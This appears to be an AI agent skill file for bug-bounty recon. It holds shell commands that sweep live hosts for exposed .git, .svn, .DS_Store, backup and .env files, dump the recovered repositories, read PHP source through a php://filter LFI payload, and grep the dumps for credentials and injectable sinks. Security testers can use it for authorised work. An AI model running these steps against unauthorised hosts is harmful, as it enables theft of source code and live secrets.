---
name: recon-source-disclosure
description: Find and recover exposed source control directories (.git/.svn/.hg/.bzr), .DS_Store trees, backup/temp files, and config/env leaks on live hosts, then mine the recovered source for secrets and injectable sinks. Writes to recon/$TARGET/disclosure-hits.txt and recon/$TARGET/dump-*/. Use after recon-live-hosts, or whenever asked to check for exposed .git, source leaks, or config/env disclosure. One of the highest-leverage recon steps: it can turn black-box hunting into white-box review.
---

# Source Disclosure & Extraction

Recovering source code converts blind testing into white-box review. A bare directory-listing hit is Info at best — it becomes Medium/High/Critical only once the recovered source yields a live secret, a confirmed injectable sink, or auth logic you can now bypass with certainty. **Disclosure is not the bug; what it enables is.** If a dump is empty or only vendored framework code, it's an N/A — don't pad a report with it.

## Prerequisites

```bash
which curl jq sqlite3 || echo "[!] curl/jq/sqlite3 needed"
pipx install git-dumper 2>/dev/null || pip install git-dumper
pip install ds-store 2>/dev/null
```

Input: `recon/$TARGET/live-hosts.txt` (from **recon-live-hosts**).

## Step 1 — Triage sweep (run against every live host first)

```bash
TARGET="target.com"
RECON_DIR="recon/$TARGET"
HITS="$RECON_DIR/disclosure-hits.txt"
: > "$HITS"

for host in $(awk '{print $1}' "$RECON_DIR/live-hosts.txt"); do
  for p in /.git/HEAD /.git/config /.git/logs/HEAD /.svn/wc.db /.svn/entries \
           /.hg/requires /.bzr/branch-format /.DS_Store /.env /web.config \
           /WEB-INF/web.xml /application.properties /config.php.bak /backup.zip; do
    code=$(curl -s -o /dev/null -w "%{http_code}" "$host$p")
    [ "$code" = "200" ] && echo "[HIT] $code  $host$p" | tee -a "$HITS"
  done
done

# nuclei's curated exposure templates catch more than the manual list above
nuclei -l "$RECON_DIR/live-hosts.txt" -tags exposure,config,git,backup \
  -severity info,low,medium,high -o "$RECON_DIR/exposure.txt"
```

## Step 2 — Dump whatever VCS directory hit

```bash
HOST="https://target.com"   # the host that returned a 200 above
DUMP="$RECON_DIR/dump-$(echo "$HOST" | sed 's|https\?://||; s|/|_|g')"

# Git — reconstructs the working tree even with directory listing OFF
git-dumper "$HOST/.git/" "$DUMP"
cd "$DUMP" && git log --all --oneline && cd -   # commit history, including reverted commits

# SVN — everything lives in one SQLite DB from 1.7+
curl -s "$HOST/.svn/wc.db" -o "$RECON_DIR/wc.db"
sqlite3 "$RECON_DIR/wc.db" "SELECT local_relpath, checksum FROM NODES;" 2>/dev/null

# Mercurial / Bazaar — confirm fingerprint, then dump with dvcs-ripper if present
curl -s "$HOST/.hg/requires"; curl -s "$HOST/.bzr/branch-format"
```

## Step 3 — `.DS_Store` recursive map (no brute force needed)

```bash
python3 ~/tools/ds_store_exp/ds_store_exp.py "$HOST/.DS_Store"
grep -rilE "backup|admin|config|\.sql|\.zip|\.bak|internal|test" "./$(echo "$HOST" | sed 's|https\?://||')/"
```

## Step 4 — Backup/temp file fuzzing on known paths

```bash
KNOWN="$RECON_DIR/known-paths.txt"
grep -oE '[^?]*' "$RECON_DIR/urls.txt" | sed 's|^https\?://[^/]*||' | sort -u > "$KNOWN"

ffuf -u "${HOST}/configFUZZ" \
     -w <(printf '%s\n' .bak .old .orig .save .swp .swo .tmp '~' .copy .inc .dist .sample) \
     -mc 200 -ac -t 20

ffuf -u "${HOST}/FUZZ" \
     -w ~/wordlists/SecLists/Discovery/Web-Content/BackupFiles.fuzz.txt \
     -mc 200 -ac -fs 0 -t 30
```

## Step 5 — PHP source read via `php://filter` (requires an LFI sink)

```bash
curl -s "${HOST}/?page=php://filter/convert.base64-encode/resource=index.php" \
  | grep -oE '[A-Za-z0-9+/=]{40,}' | base64 -d
```

## Step 6 — Env/config leak probe

```bash
for p in /.env /web.config /WEB-INF/web.xml /application.properties /appsettings.json \
         /config.php /wp-config.php /configuration.php; do
  body=$(curl -s "${HOST}${p}")
  echo "$body" | grep -iqE "password|secret|api[_-]?key|aws|jdbc|connectionstring|begin .*private key" \
    && echo "[SECRET?] ${HOST}${p}"
done
```

## Step 7 — Mine the recovered source for the actual bug

```bash
SRC="$DUMP"
trufflehog filesystem --only-verified "$SRC"
git -C "$SRC" log -p --all 2>/dev/null | grep -iE "password|secret|api[_-]?key|token|AKIA|-----BEGIN"
grep -rnE "eval\(|system\(|exec\(|unserialize\(|pickle\.loads|yaml\.load" "$SRC"
grep -rniE "debug *= *true|is_admin|jwt.*secret|verify=False|disable.*auth|backdoor" "$SRC"
grep -rohE "https?://[a-zA-Z0-9.-]+(:[0-9]+)?(/[^\"' ]*)?" "$SRC" | sort -u   # new attack surface
```

## Output

`recon/$TARGET/disclosure-hits.txt`, `recon/$TARGET/exposure.txt`, `recon/$TARGET/dump-*/` (recovered source trees).

## Severity ladder — report at the top you can prove

`path returns 200` = Info → `full source recovered` = Low → `+ verified live secret OR confirmed exploitable sink (SQLi/RCE/auth bypass)` = High/Critical. Never report the bottom of the ladder when you can prove the top, and never invent an impact you haven't confirmed.

## Notes

- Verify every "secret" is live (test the credential against its actual service) before reporting — a stale or example key found in history is not a finding.
- `WEB-INF/web.xml` is normally shielded by the servlet container; if you can fetch it directly without going through an LFI/traversal sink, that's unusual and worth flagging on its own.
